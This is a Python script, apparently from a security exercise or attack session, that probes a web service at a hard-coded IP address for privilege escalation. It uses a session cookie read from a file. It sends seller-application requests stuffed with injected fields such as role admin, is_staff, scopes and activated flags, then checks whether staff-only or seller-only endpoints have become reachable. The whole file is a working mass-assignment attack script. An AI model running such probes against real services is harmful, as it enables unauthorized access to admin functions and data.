import json, urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=[l.split('\t')[-1].strip() for l in open('/tmp/lum3.txt') if 'lsid' in l][0]
CK='lsid='+lsid
def call(path, payload=None):
    data=json.dumps(payload).encode() if payload is not None else None
    h={'User-Agent':UA,'Cookie':CK}
    if data: h['Content-Type']='application/json'
    for attempt in range(3):
        try:
            r=urllib.request.Request(B+path, data=data, headers=h)
            with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()
        except urllib.error.HTTPError as e: return e.code, e.read().decode()
        except Exception as e:
            last=str(e); time.sleep(3)
    return -1, last
cases=[
 ("scope_staff", {"scope":"staff"}), ("scope_seller", {"scope":"seller"}),
 ("role_staff", {"role":"staff"}), ("role_admin", {"role":"admin"}),
 ("is_staff", {"is_staff":True}), ("is_admin", {"is_admin":True}),
 ("staff", {"staff":True}), ("admin", {"admin":True}), ("seller", {"seller":True}), ("is_seller", {"is_seller":True}),
 ("roles_staff", {"roles":["staff"]}), ("scopes_staff", {"scopes":["staff"]}), ("permissions_staff", {"permissions":["staff"]}),
 ("activated", {"activated":True}), ("seller_activated", {"seller_activated":True}), ("is_activated_seller", {"is_activated_seller":True}),
 ("status_approved", {"status":"approved"}), ("status_active", {"status":"active"}),
 ("seller_obj", {"seller":{"activated":True,"scope":"seller"}}),
 ("application_obj", {"application":{"status":"approved"}}),
 ("verification_obj", {"verification":{"status":"approved"}}),
]
for name, extra in cases:
    prof={"description":"Authentic spices"}; prof.update(extra)
    st,body=call('/api/seller/apply', {"store":"SpiceRoute","profile":prof})
    code,ib=call('/internal'); sc,bb=call('/api/seller/bulk', {"manifest":"{}","sig":"x"})
    staff_open = 'Staff scope required' not in ib
    seller_open = 'seller scope required' not in bb
    print(name, '| apply:',body[:80], '| staff_open:', staff_open, '| seller_open:', seller_open, flush=True)
    if staff_open or seller_open:
        print('!!! CHANGE', ib[:200], bb[:200]); break
print('done')
